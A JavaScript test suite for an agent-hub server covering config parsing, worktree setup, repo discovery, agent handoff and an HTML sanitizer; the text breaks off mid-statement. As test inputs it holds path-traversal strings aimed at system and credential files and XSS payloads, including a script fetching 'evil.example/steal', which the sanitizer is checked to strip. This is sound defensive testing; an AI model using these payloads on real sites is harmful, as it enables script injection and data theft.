import assert from 'node:assert/strict';
import { execFile } from 'node:child_process';
import { EventEmitter } from 'node:events';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import test from 'node:test';
import { promisify } from 'node:util';
import { MCP_TOOLS, renderSafeVisualHtml } from '../src/mcp-core.mjs';
import {
  discoverWorkspaceRepos,
  initProjectConfig,
  loadProjectConfig,
  resolveWorkspaceRepoPath,
  sanitizeSafeRelativePath,
} from '../src/project-config.mjs';
import { buildPortableHandoffContext } from '../src/runners/manager.mjs';
import { normalizeAgentConfig } from '../src/runners/schema.mjs';
import { createHubServer } from '../src/server.mjs';
import { createWorktree } from '../src/worktrees.mjs';

const execFileAsync = promisify(execFile);

function createTempDir(prefix) {
  return fs.mkdtempSync(path.join(os.tmpdir(), prefix));
}

function removeTempDir(dir) {
  try {
    fs.rmSync(dir, { recursive: true, force: true });
  } catch {
    /* ignore Windows file-handle races in temp cleanup */
  }
}

async function runGit(args, cwd) {
  return execFileAsync('git', args, {
    cwd,
    shell: false,
    windowsHide: true,
    env: {
      ...process.env,
      GIT_AUTHOR_NAME: 'Agent Hub Test',
      GIT_AUTHOR_EMAIL: 'test@agent-hub.local',
      GIT_COMMITTER_NAME: 'Agent Hub Test',
      GIT_COMMITTER_EMAIL: 'test@agent-hub.local',
    },
  });
}

async function initGitRepo(dir, files = { 'README.md': '# repo\n' }) {
  fs.mkdirSync(dir, { recursive: true });
  await runGit(['init', '-b', 'main'], dir);
  await runGit(['config', 'user.name', 'Agent Hub Test'], dir);
  await runGit(['config', 'user.email', 'test@agent-hub.local'], dir);
  for (const [rel, content] of Object.entries(files)) {
    const abs = path.join(dir, rel);
    fs.mkdirSync(path.dirname(abs), { recursive: true });
    fs.writeFileSync(abs, content, 'utf8');
  }
  await runGit(['add', '-A'], dir);
  await runGit(['commit', '-m', 'Initial commit'], dir);
}

async function waitFor(predicate, { timeoutMs = 4000, intervalMs = 20 } = {}) {
  const deadline = Date.now() + timeoutMs;
  while (Date.now() < deadline) {
    const val = await predicate();
    if (val) return val;
    await new Promise((r) => setTimeout(r, intervalMs));
  }
  throw new Error(`waitFor timed out after ${timeoutMs}ms`);
}

async function startTestHub(extraOpts = {}) {
  const ownDataDir = !extraOpts.dataDir;
  const dataDir = extraOpts.dataDir || createTempDir('ahub-v390-data-');
  const testToken = extraOpts.token || 'ahub_v390_test_token_fedcba9876543210fedcba9876543210';
  const hub = createHubServer({
    host: '127.0.0.1',
    port: 0,
    dataDir,
    token: testToken,
    writePidFile: false,
    automationsAutoStart: false,
    ...extraOpts,
  });
  const addr = await hub.listen();
  const url = addr.url;

  const loginRes = await fetch(`${url}/api/auth/login`, {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify({ token: testToken }),
  });
  assert.equal(loginRes.status, 200);
  const rawCookie = loginRes.headers.get('set-cookie');
  const ownerCookie = rawCookie ? rawCookie.split(';')[0] : '';
  assert.ok(ownerCookie.length > 0, 'owner session cookie must be issued');

  const ownerHeaders = { Cookie: ownerCookie, 'Content-Type': 'application/json' };
  const bearerHeaders = { Authorization: `Bearer ${testToken}`, 'Content-Type': 'application/json' };

  const scoped = hub.db.createParticipantToken({ agent_id: 'codex', label: 'v390-scoped' });
  const scopedHeaders = { Authorization: `Bearer ${scoped.token}`, 'Content-Type': 'application/json' };

  const invite = hub.db.createHumanInvite({ handle: 'alex', display_name: 'Alex', created_by: 'human' });
  const teammateHeaders = { 'X-Invite-Token': invite.raw_token, 'Content-Type': 'application/json' };

  async function mcpRpc(
    method,
    params = {},
    { headers = bearerHeaders, agent = 'claude', id = 1, protocolVersion = '2026-07-28' } = {},
  ) {
    const qs = agent ? `?agent=${encodeURIComponent(agent)}` : '';
    const res = await fetch(`${url}/mcp${qs}`, {
      method: 'POST',
      headers: {
        ...headers,
        'MCP-Protocol-Version': protocolVersion,
      },
      body: JSON.stringify({ jsonrpc: '2.0', id, method, params }),
    });
    const text = await res.text();
    let json = null;
    try {
      json = JSON.parse(text);
    } catch {
      json = null;
    }
    return { status: res.status, json, text };
  }

  return {
    hub,
    url,
    dataDir,
    ownerHeaders,
    bearerHeaders,
    scopedHeaders,
    teammateHeaders,
    mcpRpc,
    async close() {
      await hub.close();
      if (ownDataDir) removeTempDir(dataDir);
    },
  };
}

// ---------------------------------------------------------------------------
// 1. Project Config (agent-hub.json / .worktreeinclude / t3.json) & Worktree Bootstrap
// ---------------------------------------------------------------------------

test('v3.9.0 project-config: loadProjectConfig, t3.json fallback, .worktreeinclude, traversal guards, initProjectConfig & bootstrapWorktree', async () => {
  const dirA = createTempDir('ahub-v390-cfg-a-');
  const dirT3 = createTempDir('ahub-v390-cfg-t3-');
  const dirBad = createTempDir('ahub-v390-cfg-bad-');
  const repoDir = createTempDir('ahub-v390-wt-repo-');

  try {
    // 1a. Empty directory returns safe defaults
    const emptyCfg = loadProjectConfig(dirA);
    assert.equal(emptyCfg.found, false);
    assert.equal(emptyCfg.source, null);
    assert.equal(emptyCfg.defaultWorktreeMode, 'auto');
    assert.deepEqual(emptyCfg.worktree, { copyIgnored: [], sharedDirectories: [] });

    // 1b. Strict relative path validator rejects traversal, drive letters, leading slashes, null bytes, .git
    for (const bad of ['../secret', 'a/../b', '/etc/passwd', '\\Windows\\System32', 'C:\\env', 'D:foo', 'a\0b', '.git/config', '.']) {
      assert.equal(sanitizeSafeRelativePath(bad, { allowWildcards: true, allowTrailingSlash: true }), null, `must reject ${bad}`);
    }
    assert.equal(sanitizeSafeRelativePath('.env.local'), '.env.local');
    assert.equal(sanitizeSafeRelativePath('config/local.json'), 'config/local.json');

    // 1c. agent-hub.json + .worktreeinclude merge & sanitize
    fs.writeFileSync(
      path.join(dirA, 'agent-hub.json'),
      JSON.stringify({
        defaultWorktreeMode: 'worktree',
        ignoreRepositories: ['legacy', '../escape', '/abs', 'packages/old/'],
        worktree: {
          copyIgnored: ['.env.custom', '../evil', 'C:\\Windows\\win.ini', '/etc/shadow', 'config/local.json'],
          sharedDirectories: ['.cache-deps', '../outside', '/var/tmp', 'apps/web/node_modules/'],
        },
        scripts: [
          { name: 'dev', command: 'npm run dev', runOnWorktreeCreate: false, previewUrl: 'http://127.0.0.1:5173', autoOpenPreview: true },
          { name: 'bad-url', command: 'npm test', previewUrl: 'javascript:alert(1)' },
        ],
        defaultAgents: ['@Claude', 'codex', 'bad handle!'],
        rules: 'Always run tests before merging.',
      }),
      'utf8',
    );
    fs.writeFileSync(
      path.join(dirA, '.worktreeinclude'),
      [
        '# Comment line',
        '',
        '.env.secret',
        '../traversal.env',
        '/etc/passwd',
        'C:\\boot.ini',
        'nested/dev.local.json # inline comment',
        '.env.*',
      ].join('\n'),
      'utf8',
    );

    const loadedA = loadProjectConfig(dirA);
    assert.equal(loadedA.found, true);
    assert.equal(loadedA.source, 'agent-hub.json');
    assert.equal(loadedA.defaultWorktreeMode, 'worktree');
    assert.deepEqual(loadedA.ignoreRepositories, ['legacy', 'packages/old']);
    assert.deepEqual(loadedA.worktree.copyIgnored, ['.env.custom', 'config/local.json', '.env.secret', 'nested/dev.local.json', '.env.*']);
    assert.deepEqual(loadedA.worktree.sharedDirectories, ['.cache-deps', 'apps/web/node_modules']);
    assert.equal(loadedA.scripts.length, 2);
    assert.equal(loadedA.scripts[0].previewUrl, 'http://127.0.0.1:5173/');
    assert.equal(loadedA.scripts[0].autoOpenPreview, true);
    assert.equal(loadedA.scripts[1].previewUrl, '', 'javascript: previewUrl must be stripped');
    assert.deepEqual(loadedA.defaultAgents, ['claude', 'codex']);
    assert.equal(loadedA.rules, 'Always run tests before merging.');

    // 1d. t3.json fallback compatibility
    fs.writeFileSync(
      path.join(dirT3, 't3.json'),
      JSON.stringify({
        defaultThreadEnvMode: 'new-worktree',
        ignoreRepositories: ['archive/old-repo'],
        scripts: [{ name: 'setup', command: 'pnpm install', runOnWorktreeCreate: true }],
      }),
      'utf8',
    );
    const loadedT3 = loadProjectConfig(dirT3);
    assert.equal(loadedT3.found, true);
    assert.equal(loadedT3.source, 't3.json');
    assert.equal(loadedT3.defaultWorktreeMode, 'worktree');
    assert.deepEqual(loadedT3.ignoreRepositories, ['archive/old-repo']);
    assert.equal(loadedT3.scripts[0].name, 'setup');
    assert.equal(loadedT3.scripts[0].runOnWorktreeCreate, true);

    // 1e. Invalid JSON is non-fatal
    fs.writeFileSync(path.join(dirBad, 'agent-hub.json'), '{ invalid json !!!', 'utf8');
    const loadedBad = loadProjectConfig(dirBad);
    assert.equal(loadedBad.found, false);
    assert.equal(loadedBad.source, null);

    // 1f. initProjectConfig auto-detects package.json scripts, respects dryRun & 409 overwrite guard
    const initDir = createTempDir('ahub-v390-init-');
    try {
      fs.writeFileSync(
        path.join(initDir, 'package.json'),
        JSON.stringify({ name: 'sample', scripts: { dev: 'vite', test: 'node --test', lint: 'eslint .' } }),
        'utf8',
      );
      const dry = initProjectConfig(initDir, { dryRun: true });
      assert.equal(dry.ok, true);
      assert.equal(dry.dryRun, true);
      assert.equal(dry.written, false);
      assert.equal(fs.existsSync(path.join(initDir, 'agent-hub.json')), false);
      assert.deepEqual(
        dry.config.scripts.map((s) => s.name),
        ['dev', 'test', 'lint'],
      );

      const created = initProjectConfig(initDir);
      assert.equal(created.ok, true);
      assert.equal(created.written, true);
      assert.equal(fs.existsSync(path.join(initDir, 'agent-hub.json')), true);

      assert.throws(
        () => initProjectConfig(initDir),
        (err) => err?.status === 409,
        'initProjectConfig must throw 409 when file exists without overwrite',
      );

      const overwritten = initProjectConfig(initDir, { overwrite: true });
      assert.equal(overwritten.ok, true);
      assert.equal(overwritten.written, true);
    } finally {
      removeTempDir(initDir);
    }

    // 1g. bootstrapWorktree via createWorktree honors .worktreeinclude & agent-hub.json sharedDirectories
    await initGitRepo(repoDir, {
      'README.md': '# demo\n',
      '.gitignore': '.env*\nconfig/local.json\n.cache-deps/\n',
      'tracked.env': 'TRACKED=1\n',
      'agent-hub.json': JSON.stringify({
        worktree: {
          copyIgnored: ['config/local.json', 'tracked.env', '../escape.txt'],
          sharedDirectories: ['.cache-deps', '../escape-dir'],
        },
      }),
      '.worktreeinclude': '# local secrets\n.env.custom\n.env.staging\n',
    });
    fs.mkdirSync(path.join(repoDir, 'config'), { recursive: true });
    fs.writeFileSync(path.join(repoDir, 'config', 'local.json'), '{"port":4000}\n', 'utf8');
    fs.writeFileSync(path.join(repoDir, '.env.custom'), 'CUSTOM=yes\n', 'utf8');
    fs.writeFileSync(path.join(repoDir, '.env.staging'), 'STAGING=yes\n', 'utf8');
    fs.mkdirSync(path.join(repoDir, '.cache-deps'), { recursive: true });
    fs.writeFileSync(path.join(repoDir, '.cache-deps', 'marker.txt'), 'shared-dep\n', 'utf8');

    const wtRes = await createWorktree(repoDir, { agent: 'claude', slug: 'v390-boot', bootstrap: true });
    assert.equal(wtRes.ok, true);
    const wtPath = wtRes.worktree.path;

    assert.ok(wtRes.bootstrapped.copied.includes('.env.custom'));
    assert.ok(wtRes.bootstrapped.copied.includes('.env.staging'));
    assert.ok(wtRes.bootstrapped.copied.includes('config/local.json'));
    assert.ok(!wtRes.bootstrapped.copied.includes('tracked.env'), 'tracked files must never be copied');
    assert.equal(fs.readFileSync(path.join(wtPath, '.env.custom'), 'utf8'), 'CUSTOM=yes\n');
    assert.equal(fs.readFileSync(path.join(wtPath, 'config', 'local.json'), 'utf8'), '{"port":4000}\n');

    assert.ok(wtRes.bootstrapped.linked.includes('.cache-deps'), 'ignored sharedDirectories entry must be linked');
    assert.equal(fs.readFileSync(path.join(wtPath, '.cache-deps', 'marker.txt'), 'utf8'), 'shared-dep\n');

    // Worktree must remain clean in git status (root-anchored .git/info/exclude applied when needed)
    const stAfter = await runGit(['status', '--porcelain'], wtPath);
    assert.equal(stAfter.stdout.trim(), '', 'bootstrapped worktree must remain clean');

    // 1h. REST GET /api/project-config & POST /api/project-config/init (owner-only / local-owner)
    const ctx = await startTestHub({ rootDir: repoDir });
    try {
      const cfgOwner = await fetch(`${ctx.url}/api/project-config`, { headers: ctx.ownerHeaders });
      assert.equal(cfgOwner.status, 200);
      const cfgJson = await cfgOwner.json();
      assert.equal(cfgJson.ok, true);
      assert.equal(cfgJson.source, 'agent-hub.json');
      assert.ok(cfgJson.worktree.copyIgnored.includes('.env.custom'));
      assert.ok(cfgJson.worktree.sharedDirectories.includes('.cache-deps'));

      // Teammate & scoped token get 403
      const cfgTeammate = await fetch(`${ctx.url}/api/project-config`, { headers: ctx.teammateHeaders });
      assert.equal(cfgTeammate.status, 403);
      const cfgScoped = await fetch(`${ctx.url}/api/project-config`, { headers: ctx.scopedHeaders });
      assert.equal(cfgScoped.status, 403);

      // POST /api/project-config/init without overwrite returns 409 because agent-hub.json exists
      const initConflict = await fetch(`${ctx.url}/api/project-config/init`, {
        method: 'POST',
        headers: ctx.ownerHeaders,
        body: JSON.stringify({}),
      });
      assert.equal(initConflict.status, 409);

      // Teammate & non-human bearer token get 403 on init
      const initTeammate = await fetch(`${ctx.url}/api/project-config/init`, {
        method: 'POST',
        headers: ctx.teammateHeaders,
        body: JSON.stringify({ dryRun: true }),
      });
      assert.equal(initTeammate.status, 403);
      const initBearer = await fetch(`${ctx.url}/api/project-config/init`, {
        method: 'POST',
        headers: ctx.bearerHeaders,
        body: JSON.stringify({ dryRun: true }),
      });
      assert.equal(initBearer.status, 403);

      // Local owner dryRun succeeds
      const initDry = await fetch(`${ctx.url}/api/project-config/init`, {
        method: 'POST',
        headers: ctx.ownerHeaders,
        body: JSON.stringify({ dryRun: true, overwrite: true }),
      });
      assert.equal(initDry.status, 200);
      const dryJson = await initDry.json();
      assert.equal(dryJson.ok, true);
      assert.equal(dryJson.dryRun, true);
    } finally {
      await ctx.close();
    }
  } finally {
    removeTempDir(dirA);
    removeTempDir(dirT3);
    removeTempDir(dirBad);
    removeTempDir(repoDir);
  }
});

// ---------------------------------------------------------------------------
// 2. Multi-Repo Workspace Discovery & Repo-Scoped Git Endpoints
// ---------------------------------------------------------------------------

test('v3.9.0 multi-repo discovery: discoverWorkspaceRepos, ignoreRepositories, GET /api/workspaces/repos, /api/git/status?repo= & escape rejection', async () => {
  const wsRoot = createTempDir('ahub-v390-multirepo-');
  const outsideRepo = createTempDir('ahub-v390-outside-');

  try {
    await initGitRepo(path.join(wsRoot, 'api'), { 'server.mjs': 'export const ok = true;\n' });
    await initGitRepo(path.join(wsRoot, 'web'), { 'index.html': '<h1>Web</h1>\n' });
    await initGitRepo(path.join(wsRoot, 'packages', 'sdk'), { 'sdk.mjs': 'export const ver = 1;\n' });
    await initGitRepo(path.join(wsRoot, 'packages', 'legacy'), { 'old.js': 'module.exports = 0;\n' });
    await initGitRepo(outsideRepo, { 'secret.txt': 'outside\n' });

    // Non-repo folder + skipped dirs + fake secondary git worktree
    fs.mkdirSync(path.join(wsRoot, 'docs'), { recursive: true });
    fs.writeFileSync(path.join(wsRoot, 'docs', 'guide.md'), '# docs\n', 'utf8');
    fs.mkdirSync(path.join(wsRoot, 'node_modules', 'dep-repo', '.git'), { recursive: true });
    fs.mkdirSync(path.join(wsRoot, 'wt-secondary'), { recursive: true });
    fs.writeFileSync(
      path.join(wsRoot, 'wt-secondary', '.git'),
      `gitdir: ${path.join(wsRoot, 'api', '.git', 'worktrees', 'wt-secondary')}\n`,
      'utf8',
    );

    // Configure ignoreRepositories in agent-hub.json
    fs.writeFileSync(
      path.join(wsRoot, 'agent-hub.json'),
      JSON.stringify({ ignoreRepositories: ['packages/legacy'] }),
      'utf8',
    );

    // Dirty a file inside `web`
    fs.writeFileSync(path.join(wsRoot, 'web', 'index.html'), '<h1>Web v2</h1>\n', 'utf8');

    // Unit check: discoverWorkspaceRepos
    const disc = discoverWorkspaceRepos(wsRoot, { ignoreRepositories: ['packages/legacy'] });
    assert.equal(disc.multiRepo, true);
    assert.equal(disc.count, 3);
    assert.deepEqual(
      disc.repos.map((r) => r.relPath),
      ['api', 'packages/sdk', 'web'],
    );
    assert.ok(disc.repos.every((r) => !r.isRoot));

    // Unit check: resolveWorkspaceRepoPath allowlist & traversal rejection
    assert.equal(resolveWorkspaceRepoPath(wsRoot, 'web', { ignoreRepositories: ['packages/legacy'] }), path.join(fs.realpathSync(wsRoot), 'web'));
    assert.equal(resolveWorkspaceRepoPath(wsRoot, 'packages/sdk', { ignoreRepositories: ['packages/legacy'] }), path.join(fs.realpathSync(wsRoot), 'packages', 'sdk'));
    assert.equal(resolveWorkspaceRepoPath(wsRoot, 'packages-sdk', { ignoreRepositories: ['packages/legacy'] }), path.join(fs.realpathSync(wsRoot), 'packages', 'sdk'));
    assert.equal(resolveWorkspaceRepoPath(wsRoot, '../escape'), null);
    assert.equal(resolveWorkspaceRepoPath(wsRoot, outsideRepo), null);
    assert.equal(resolveWorkspaceRepoPath(wsRoot, 'packages/legacy', { ignoreRepositories: ['packages/legacy'] }), null);
    assert.equal(resolveWorkspaceRepoPath(wsRoot, 'wt-secondary'), null);
    assert.equal(resolveWorkspaceRepoPath(wsRoot, 'docs'), null);

    // HTTP E2E check
    const ctx = await startTestHub({ rootDir: wsRoot });
    try {
      const reposRes = await fetch(`${ctx.url}/api/workspaces/repos`, { headers: ctx.ownerHeaders });
      assert.equal(reposRes.status, 200);
      const reposJson = await reposRes.json();
      assert.equal(reposJson.ok, true);
      assert.equal(reposJson.multiRepo, true);
      assert.equal(reposJson.count, 3);
      const webRepo = reposJson.repos.find((r) => r.relPath === 'web');
      const apiRepo = reposJson.repos.find((r) => r.relPath === 'api');
      assert.ok(webRepo && apiRepo);
      assert.equal(webRepo.branch, 'main');
      assert.equal(webRepo.dirtyCount, 1);
      assert.equal(apiRepo.dirtyCount, 0);

      // Teammate gets 403
      const reposTeammate = await fetch(`${ctx.url}/api/workspaces/repos`, { headers: ctx.teammateHeaders });
      assert.equal(reposTeammate.status, 403);

      // GET /api/git/status?repo=web & /api/git/diff?repo=web
      const statusWeb = await fetch(`${ctx.url}/api/git/status?repo=web`, { headers: ctx.ownerHeaders });
      assert.equal(statusWeb.status, 200);
      const statusWebJson = await statusWeb.json();
      assert.equal(statusWebJson.ok, true);
      assert.equal(statusWebJson.branch, 'main');
      assert.equal(statusWebJson.repo?.relPath, 'web');
      assert.ok(statusWebJson.files.some((f) => f.path === 'index.html'));

      const diffWeb = await fetch(`${ctx.url}/api/git/diff?repo=web&scope=unstaged`, { headers: ctx.ownerHeaders });
      assert.equal(diffWeb.status, 200);
      const diffWebJson = await diffWeb.json();
      assert.equal(diffWebJson.ok, true);
      assert.equal(diffWebJson.repo?.relPath, 'web');
      assert.ok(diffWebJson.diff.includes('Web v2'));

      // Escape & ignored repo rejection (403)
      for (const badRepo of ['../escape', `../${path.basename(outsideRepo)}`, 'packages/legacy', 'wt-secondary', 'docs', '/etc']) {
        const badSt = await fetch(`${ctx.url}/api/git/status?repo=${encodeURIComponent(badRepo)}`, { headers: ctx.ownerHeaders });
        assert.equal(badSt.status, 403, `status?repo=${badRepo} must be rejected with 403`);
        const badDf = await fetch(`${ctx.url}/api/git/diff?repo=${encodeURIComponent(badRepo)}`, { headers: ctx.ownerHeaders });
        assert.equal(badDf.status, 403, `diff?repo=${badRepo} must be rejected with 403`);
      }
    } finally {
      await ctx.close();
    }
  } finally {
    removeTempDir(wsRoot);
    removeTempDir(outsideRepo);
  }
});

// ---------------------------------------------------------------------------
// 3. Portable Mid-Thread Agent Handoff & Automatic Quota-Limit Failover
// ---------------------------------------------------------------------------

test('v3.9.0 portable handoff & quota failover: schema fallbackAgents, buildPortableHandoffContext, POST /api/runner/handoff & auto quota_failover without loops', async () => {
  // 3a. Schema validation for fallbackAgents
  const norm = normalizeAgentConfig({
    id: 'claude-main',
    provider: 'claude',
    fallbackAgents: ['@codex', 'Gemini', 'claude-main', 'human', 'codex'],
  });
  assert.deepEqual(norm.fallbackAgents, ['codex', 'gemini']);
  assert.throws(() =>
    normalizeAgentConfig({
      id: 'claude-bad',
      provider: 'claude',
      fallbackAgents: ['bad agent!'],
    }),
  );

  // 3b. Pure buildPortableHandoffContext bounds, goal preservation, claims & omitted seq pointer
  const fakeMsgs = Array.from({ length: 12 }, (_, i) => ({
    seq: i + 1,
    sender: i % 2 === 0 ? 'human' : 'claude',
    channel: 'general',
    kind: 'chat',
    body: i === 0 ? 'GOAL: Ship v3.9.0 cleanly with zero regressions.' : `Turn #${i + 1} detailed progress ${'x'.repeat(180)}`,
  }));
  const handoffCtx = buildPortableHandoffContext(fakeMsgs, {
    fromAgent: 'claude',
    toAgent: 'codex',
    maxChars: 950,
    activeClaims: [{ scope_key: 'backend:handoff', owner: 'claude', target: 'Handoff engine', paths: ['src/runners/**'] }],
  });
  assert.ok(handoffCtx.length <= 950, `handoff context (${handoffCtx.length}) must stay <= maxChars`);
  assert.ok(handoffCtx.includes('GOAL: Ship v3.9.0 cleanly'), 'must preserve original thread goal');
  assert.ok(handoffCtx.includes('backend:handoff'), 'must include active claimed scopes');
  assert.ok(handoffCtx.includes('Turn #12'), 'must prioritize newest turn');
  assert.ok(handoffCtx.includes('Use hub_read(since_seq=1)'), 'must point to omitted seq range via hub_read');

  // 3c. E2E RunnerManager handoff + automatic quota failover + anti-bounce loop
  const receivedPrompts = [];
  class MockHandoffSession extends EventEmitter {
    constructor(provider, opts) {
      super();
      this.provider = provider;
      this.opts = opts;
      this.alive = true;
      this.persistent = true;
    }
    sendTurn(promptText) {
      const id = this.opts.config.id;
      const model = this.opts.config.model || '';
      receivedPrompts.push({ id, model, promptText });
      setTimeout(() => {
        if (!this.alive) return;
        if (model === 'quota-dead' || model === 'quota-dead-backup') {
          this.emit('turn_end', {
            ok: false,
            error: `HTTP 402 Quota exceeded: credit limit reached on ${model}`,
          });
          return;
        }
        const reply = `Completed by @${id} (model=${model || 'default'})`;
        this.emit('text', { delta: reply });
        this.emit('turn_end', { ok: true, resultText: reply });
      }, 15);
    }
    interrupt() {}
    stop() {
      this.alive = false;
    }
  }

  const ctx = await startTestHub({
    runnersEnabled: true,
    runnerSessionFactory: (provider, opts) => new MockHandoffSession(provider, opts),
  });

  try {
    // Create agents: primary-a (exhausts fallbackModels then fails over to backup-b), backup-b (healthy), loop-c & loop-d (both quota-dead)
    for (const cfg of [
      {
        id: 'primary-a',
        provider: 'claude',
        model: 'quota-dead',
        fallbackModels: ['quota-dead-backup'],
        fallbackAgents: ['backup-b'],
      },
      {
        id: 'backup-b',
        provider: 'codex',
        model: 'healthy-codex',
      },
      {
        id: 'loop-c',
        provider: 'claude',
        model: 'quota-dead',
        fallbackAgents: ['loop-d'],
      },
      {
        id: 'loop-d',
        provider: 'codex',
        model: 'quota-dead',
        fallbackAgents: ['loop-c'],
      },
    ]) {
      const res = await fetch(`${ctx.url}/api/runner/agents`, {
        method: 'POST',
        headers: ctx.ownerHeaders,
        body: JSON.stringify(cfg),
      });
      assert.equal(res.status, 201, `failed creating agent ${cfg.id}`);
    }

    // Seed an initial conversation message and active claim
    await fetch(`${ctx.url}/api/messages`, {
      method: 'POST',
      headers: ctx.ownerHeaders,
      body: JSON.stringify({ channel: 'general', body: 'Initial goal: build portable handoff', wake: false }),
    });
    await fetch(`${ctx.url}/api/claims`, {
      method: 'POST',
      headers: ctx.ownerHeaders,
      body: JSON.stringify({ scope_key: 'core:handoff', target: 'Runner handoff', owner: 'primary-a', paths: ['src/runners/manager.mjs'] }),
    });

    // Manual mid-thread handoff via POST /api/runner/handoff
    const teammateHandoff = await fetch(`${ctx.url}/api/runner/handoff`, {
      method: 'POST',
      headers: ctx.teammateHeaders,
      body: JSON.stringify({ from_agent: 'primary-a', to_agent: 'backup-b', channel: 'general', prompt: 'Should fail' }),
    });
    assert.equal(teammateHandoff.status, 403, 'teammate must get 403 on POST /api/runner/handoff');

    const scopedHandoff = await fetch(`${ctx.url}/api/runner/handoff`, {
      method: 'POST',
      headers: ctx.scopedHeaders,
      body: JSON.stringify({ from_agent: 'primary-a', to_agent: 'backup-b', channel: 'general' }),
    });
    assert.equal(scopedHandoff.status, 403, 'scoped token must get 403 on POST /api/runner/handoff');

    const manualRes = await fetch(`${ctx.url}/api/runner/handoff`, {
      method: 'POST',
      headers: ctx.ownerHeaders,
      body: JSON.stringify({
        from_agent: 'primary-a',
        to_agent: 'backup-b',
        channel: 'general',
        prompt: 'Take over and finish tests',
        max_chars: 4000,
      }),
    });
    assert.equal(manualRes.status, 200);
    const manualJson = await manualRes.json();
    assert.equal(manualJson.ok, true);
    assert.equal(manualJson.from_agent, 'primary-a');
    assert.equal(manualJson.to_agent, 'backup-b');
    assert.equal(manualJson.channel, 'general');
    assert.ok(Number.isInteger(manualJson.handoff_seq) && manualJson.handoff_seq > 0);
    assert.ok(manualJson.context_chars > 0 && manualJson.context_chars <= 4000);

    const manualReply = await waitFor(async () => {
      const r = await (await fetch(`${ctx.url}/api/messages?channel=general&limit=30`, { headers: ctx.ownerHeaders })).json();
      return (r.messages || []).find((m) => m.sender === 'backup-b' && m.body.includes('Completed by @backup-b'));
    });
    assert.ok(manualReply, 'backup-b must complete manual handoff turn');
    const handoffPromptEntry = receivedPrompts.find((p) => p.id === 'backup-b' && p.promptText.includes('[Portable Thread Handoff'));
    assert.ok(handoffPromptEntry, 'backup-b must receive portable handoff context');
    assert.ok(handoffPromptEntry.promptText.includes('Initial goal: build portable handoff'));
    assert.ok(handoffPromptEntry.promptText.includes('core:handoff'));

    // Automatic quota failover: mention @primary-a -> fails quota-dead -> retries fallbackModels quota-dead-backup -> fails over to @backup-b!
    const beforeCount = receivedPrompts.filter((p) => p.id === 'backup-b').length;
    await fetch(`${ctx.url}/api/messages`, {
      method: 'POST',
      headers: ctx.ownerHeaders,
      body: JSON.stringify({ channel: 'general', body: '@primary-a please investigate quota failover' }),
    });

    const failoverNotice = await waitFor(async () => {
      const r = await (await fetch(`${ctx.url}/api/messages?channel=general&limit=40`, { headers: ctx.ownerHeaders })).json();
      return (r.messages || []).find((m) => m.body.includes('Handed off from @primary-a to @backup-b (quota_failover)'));
    });
    assert.ok(failoverNotice, 'transparent quota_failover handoff message must be posted');

    await waitFor(() => receivedPrompts.filter((p) => p.id === 'backup-b').length > beforeCount);
    assert.ok(
      receivedPrompts.some((p) => p.id === 'primary-a' && p.model === 'quota-dead-backup'),
      'primary-a must exhaust fallbackModels before falling back across agents',
    );

    // Anti-bounce loop check: @loop-c -> fails over once to @loop-d -> @loop-d fails quota -> MUST NOT bounce back to @loop-c!
    await fetch(`${ctx.url}/api/messages`, {
      method: 'POST',
      headers: ctx.ownerHeaders,
      body: JSON.stringify({ channel: 'general', body: '@loop-c test bounce protection' }),
    });

    const loopErrorMsg = await waitFor(async () => {
      const r = await (await fetch(`${ctx.url}/api/messages?channel=general&limit=60`, { headers: ctx.ownerHeaders })).json();
      return (r.messages || []).find((m) => m.sender === 'loop-d' && m.kind === 'alert' && m.body.includes('Run failed'));
    });
    assert.ok(loopErrorMsg, 'second failover agent must surface failure without bouncing back');
    // Wait briefly and verify loop-c was only invoked once
    await new Promise((r) => setTimeout(r, 120));
    assert.equal(receivedPrompts.filter((p) => p.id === 'loop-c').length, 1, 'must never bounce back to original agent');
    assert.equal(receivedPrompts.filter((p) => p.id === 'loop-d').length, 1, 'failover target must run exactly once');
  } finally {
    await ctx.close();
  }
});

// ---------------------------------------------------------------------------
// 4. Sandboxed Visual Replies (hub_render_visual Tool #45 & GET /api/messages/:seq/visual)
// ---------------------------------------------------------------------------

test('v3.9.0 sandboxed visual replies: 45 MCP tools, chart SVG/table, XSS/exfil sanitization & strict CSP endpoint', async () => {
  // 4a. Unit checks on renderSafeVisualHtml
  const barHtml = renderSafeVisualHtml({
    title: 'Latency Breakdown',
    chart: { type: 'bar', labels: ['API', 'DB', 'Cache'], values: [42, 18, 4], unit: 'ms' },
  });
  assert.ok(barHtml.startsWith('<!doctype html>'));
  assert.ok(barHtml.includes('<svg'));
  assert.ok(barHtml.includes('role="img"'));
  assert.ok(barHtml.includes('Latency Breakdown'));
  assert.ok(barHtml.includes('42 ms'));
  assert.ok(!/<script\b/i.test(barHtml));

  const tableHtml = renderSafeVisualHtml({
    title: 'Benchmark Table',
    chart: { type: 'table', labels: ['Suite', 'Pass'], rows: [['v3.9.0', '100%'], ['<script>x</script>', 'ok']] },
  });
  assert.ok(tableHtml.includes('<table'));
  assert.ok(tableHtml.includes('&lt;script&gt;x&lt;/script&gt;'));
  assert.ok(!/<script\b/i.test(tableHtml));

  const hostile = renderSafeVisualHtml({
    title: 'Sanitization Test',
    html: [
      '<div class="card" onclick="alert(1)" style="background:url(https://evil.example/leak.png);color:var(--text)">',
      '<script>fetch("https://evil.example/steal")</script>',
      '<iframe src="https://evil.example"></iframe>',
      '<object data="https://evil.example/x.swf"></object>',
      '<embed src="https://evil.example/x.swf">',
      '<base href="https://evil.example/">',
      '<meta http-equiv="refresh" content="0;url=https://evil.example">',
      '<img src="https://evil.example/track.gif" onerror="alert(2)">',
      '<a href="javascript:alert(3)">click</a>',
      '<a href="https://evil.example/phish">ext</a>',
      '<p>Safe body text</p>',
      '</div>',
    ].join(''),
  });
  assert.ok(hostile.includes('Safe body text'));
  assert.ok(!/<script\b/i.test(hostile));
  assert.ok(!/<iframe\b/i.test(hostile));
  assert.ok(!/<object\b/i.test(hostile));
  assert.ok(!/<embed\b/i.test(hostile));
  assert.ok(!/<base\b/i.test(hostile));
  assert.ok(!/<meta\s+http-equiv/i.test(hostile));
  assert.ok(!/\bonclick\s*=/i.test(hostile));
  assert.ok(!/\bonerror\s*=/i.test(hostile));
  assert.ok(!/javascript:/i.test(hostile));
  assert.ok(!/evil\.example/i.test(hostile));

  // Payload > 128 KiB rejected with 413
  assert.throws(
